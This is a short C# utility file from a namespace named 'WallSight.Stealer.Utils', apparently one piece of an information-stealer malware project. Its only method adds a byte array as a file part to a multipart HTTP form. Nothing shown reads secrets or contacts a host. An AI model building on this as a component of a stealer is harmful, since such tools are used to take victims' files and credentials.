using System.Net.Http.Headers;

namespace WallSight.Stealer.Utils;

public static class FileSys
{
    public static void AddFile(
        MultipartFormDataContent form,
        byte[] data,
        string fileName,
        string fieldName
    )
    {
        if (data is null || data.Length == 0)
            return;

        var fileContent = new ByteArrayContent(data);
        fileContent.Headers.ContentType = new MediaTypeHeaderValue("application/octet-stream");
        form.Add(fileContent, fieldName, fileName);
    }
}
